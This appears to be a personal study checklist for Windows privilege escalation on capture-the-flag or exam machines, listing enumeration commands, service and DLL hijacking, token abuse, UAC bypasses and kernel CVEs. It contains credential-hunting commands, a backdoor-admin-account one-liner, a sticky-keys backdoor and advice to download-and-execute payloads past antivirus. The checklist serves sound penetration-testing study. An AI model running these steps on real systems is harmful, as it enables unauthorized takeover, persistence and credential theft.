# 🪟 WINDOWS PRIVILEGE ESCALATION — CHECKLIST
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR] The Loop
> `IDENTITY → PRIVS → SERVICES → TASKS → FILES → REGISTRY → CREDS → TOKENS → KERNEL`
>
> **Rule:** open with `whoami /priv` and `systeminfo`. SeImpersonate + missing patches solve 70% of Windows boxes.
> 🗂️ Section cockpit → [[🗂️ WINPE_HUB]]  ·  🔝 Auto-enum → [[🔝WinPeas_Flow]]

---

## 🎖️ `whoami /priv` → PLAY (check this first)

> [!DANGER] The reflex table that ends Windows boxes
> | Privilege | Reflex |
> | :--- | :--- |
> | `SeImpersonate` / `SeAssignPrimaryToken` | 🥔 PrintSpoofer / Potato → SYSTEM — [[🎭 11_SeImpersonate]] |
> | `SeDebugPrivilege` | Dump LSASS / inject — [[🐛 12_SeDebug]] |
> | `SeTakeOwnership` | Seize a protected file — [[📂 13_SeTakeOwnership]] |
> | `SeBackup` / `SeRestore` | Read SAM+SYSTEM / NTDS, or overwrite a SYSTEM binary — [[🗄️ 10_SeBackup_SeRestore]] |
> | `SeLoadDriver` | BYOVD → kernel → SYSTEM — [[🚗 SeLoadDriver]] |
> | `SeManageVolume` | Full write on `C:\` → DLL hijack — [[💾 SeManageVolume]] |

## 🧭 FINDING → LANE (triage)

> [!question]- Enum gave me X → go here (expand)
> | Finding | Lane |
> | :--- | :--- |
> | Writable service binary/path | Phase 2 → [[🔓 08_Weak_Service_Permissions]] |
> | Missing/hijackable DLL | Phase 2 → [[💊 09_DLL_Hijacking]] |
> | `AlwaysInstallElevated = 1` | Phase 5 (instant SYSTEM) |
> | Privileged group membership | Phase 7 → [[👑 17_BuiltIn_Groups]] |
> | Creds in files/registry | Phase 6 → [[🔑 15_Credentials]] |
> | Local admin, non-elevated | Phase 8 UAC bypass → [[🛡️ 14_UAC]] |
> | Only missing patches | Phase 9 (last resort) → [[🌽 16_Kernel]] |

---

> [!CHECK] **Phase 1: Initial Enumeration (Who & What am I?)**
> - [ ] Check current user & groups: `whoami` and `net user %USERNAME%` *(Look for Local Admin, Backup Operators, Print Operators, etc.)*
> - [ ] Check privileges: `whoami /priv` *(Look for `SeImpersonatePrivilege`, `SeDebugPrivilege`, `SeTakeOwnershipPrivilege`)*
> - [ ] Check OS & Patch level: `systeminfo` *(Note the OS version and Hotfixes to check for missing CVEs)*
> - [ ] Check network & open ports: `netstat -ano | findstr LISTENING` *(Look for internal services restricted to localhost)*
> - [ ] Check running processes: `tasklist /SVC` or `Get-Process` *(Look for AV, EDR, or custom admin tools running as SYSTEM)*

---

> [!CHECK] **Phase 2: Service Misconfigurations (The Golden Path)**
> - [ ] Check for Unquoted Service Paths: `wmic service get name,pathname | findstr /i /v "C:\Windows\\" | findstr /i /v """` *(If a path is `C:\Program Files\App\folder name\app.exe`, you can drop a malicious `folder.exe`)*
> - [ ] Check for Modifiable Service Binaries: Use `accesschk.exe` or `icacls` to see if your user can overwrite the `.exe` of a service running as SYSTEM.
> - [ ] Check for Modifiable Service Configs: Can you change the `BINARY_PATH_NAME` of a service to point to your malicious payload? (`sc qc <service_name>`)
> - [ ] Check for Service DLL Hijacking: Look for services loading DLLs from writable directories (use ProcMon or check `C:\Windows\System32` for missing DLLs).

---

> [!CHECK] **Phase 3: Scheduled Tasks & Startup Items**
> - [ ] Enumerate Scheduled Tasks: `schtasks /query /fo LIST /v` or PowerShell `Get-ScheduledTask`
> - [ ] Check Task Permissions: Look for tasks running as SYSTEM that execute scripts/binaries. Can you write to the folder where that script lives?
> - [ ] Check Registry Autoruns: `reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` *(and `HKCU`)*. Can you modify the binary path?

---

> [!CHECK] **Phase 4: File System & PATH Hijacking**
> - [ ] Check `$PATH` / `%PATH%` hijacking: `echo $env:PATH` *(If a writable directory like `C:\Temp` is listed before `C:\Windows\System32`, drop a malicious `cmd.exe` or `powershell.exe`)*
> - [ ] Find writable directories: Look for `C:\`, `C:\Program Files\`, or `C:\Scripts\` where your user has `Write` or `Modify` permissions.
> - [ ] Check for leftover files: Look in `C:\Users\Public`, `C:\Temp`, and web directories (`C:\inetpub\wwwroot`) for writable scripts or configs.

---

> [!CHECK] **Phase 5: Registry & System Misconfigurations**
> - [ ] Check "AlwaysInstallElevated":
>   - `reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated`
>   - `reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated`
>   - *(If both are `0x1`, generate a malicious `.msi` and run it for SYSTEM!)*
> - [ ] Check Modifiable Registry Autoruns: Use `accesschk.exe -wvu "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"` to see if you can change a startup executable.
> - [ ] Check for weak DACLs on Registry Keys: Look for registry keys owned by your user or writable by `BUILTIN\Users`.

---

> [!CHECK] **Phase 6: Credential & Secret Hunting**
> - [ ] Check SAM/SYSTEM/SECURITY hives: Are they backed up in `C:\Windows\Repair` or `C:\Windows\System32\config\RegBack`?
> - [ ] Hunt for Passwords in Files: `findstr /si 'password' *.xml *.ini *.txt *.config` *(Check `web.config`, `unattend.xml`, `sysprep.inf`)*
> - [ ] Check for Autologon credentials: `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"`
> - [ ] Check DPAPI & Credential Manager: Look for saved RDP credentials, Putty sessions, or KeePass databases.
> - [ ] Check User/Computer Descriptions: `net user` or PowerShell `Get-LocalUser` *(Admins sometimes lazily type passwords in the description field!)*

---

> [!CHECK] **Phase 7: Token & Group Abuse**
> - [ ] SeImpersonate / SeAssignPrimaryToken: If you have these, use **PrintSpoofer** or **Juicy Potato** to get SYSTEM.
> - [ ] Backup Operators: If in this group, you can read the `C:\Windows\NTDS\ntds.dit` and `SYSTEM` hive over the network, or replace `utilman.exe` / `sethc.exe` for sticky-keys backdoor.
> - [ ] Print Operators: Can load malicious drivers to get SYSTEM.
> - [ ] DNSAdmins: Can load a malicious DLL via the DNS service (`dnscmd /config /serverlevelplugindll`).

---

> [!CHECK] **Phase 8: UAC Bypass (Local Admin to SYSTEM)**
> - [ ] Check UAC Level: If you are a Local Admin but stuck in a non-elevated prompt, try UAC bypasses.
> - [ ] Common Bypasses: `fodhelper.exe`, `computerdefaults.exe`, `eventvwr.exe`, or use the `UACME` tool.

---

> [!DANGER] **Phase 9: Kernel & CVE Exploits (Last Resort)**
> **Warning:** Kernel exploits can crash the system or trigger AV. Use only when all other paths are exhausted.
> - [ ] Check for PrintNightmare (CVE-2021-34527): Is the Print Spooler running? (`sc query spooler`). Use Cube0x0's exploit.
> - [ ] Check for CVE-2019-1388: Look for the old `hhupd.exe` (HTML Help). Run as admin, click the certificate link, and launch `cmd.exe` from the "Save As" dialog.
> - [ ] Check for Potatoes: SweetPotato / RoguePotato for service account escalation.
> - [ ] Run Watson / Seatbelt: To automatically find missing local patches and CVEs.

---

> [!EXAMPLE] **Phase 10: Automated Enumeration (The Safety Net)**
> ```powershell
> # 1. WinPEAS
> winpeas.exe cmd fast
>
> # 2. PowerUp
> powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Invoke-AllChecks"
>
> # 3. PrivescCheck
> powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck"
> ```

---

> [!ATTENTION] **Pro-Tips for Windows Execution**
> - [ ] **Use `accesschk.exe`:** (from Sysinternals) to quickly check file and service permissions without typing long `icacls` commands.
> - [ ] **Verify script execution context:** If you find a writable script, check *how* it's executed. If it's run by a Scheduled Task as SYSTEM, just append `net user hacker Password123! /add` and `net localgroup administrators hacker /add`.
> - [ ] **LOLBAS is your friend:** If you can't upload `nc.exe` or `mimikatz.exe` because of AV, use native Windows binaries (`certutil`, `bitsadmin`, `mshta`, `rundll32`) to download and execute your payloads.
> - [ ] **Never skip Phase 5 (AlwaysInstallElevated):** It's a massive, instant SYSTEM win if the admin left it enabled.

---

> [!SUCCESS] **Root Obtained**
> - [ ] `whoami` → `nt authority\system`
> - [ ] Capture `local.txt` / `user.txt`
> - [ ] Capture `proof.txt` / `root.txt`
> - [ ] Record exact exploitation path → [[05_Command_Log]]
> - [ ] Take proof screenshot → [[📸 04_Evidence_Collection]]

---

## 🔗 Related
🗂️ [[🗂️ WINPE_HUB]] · [[🔝WinPeas_Flow]] · [[🎖️ 03_Privileges]] · [[🎭 11_SeImpersonate]] · [[💊 Pillaging]] · [[🆘 05_WHEN_STUCK]]

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]
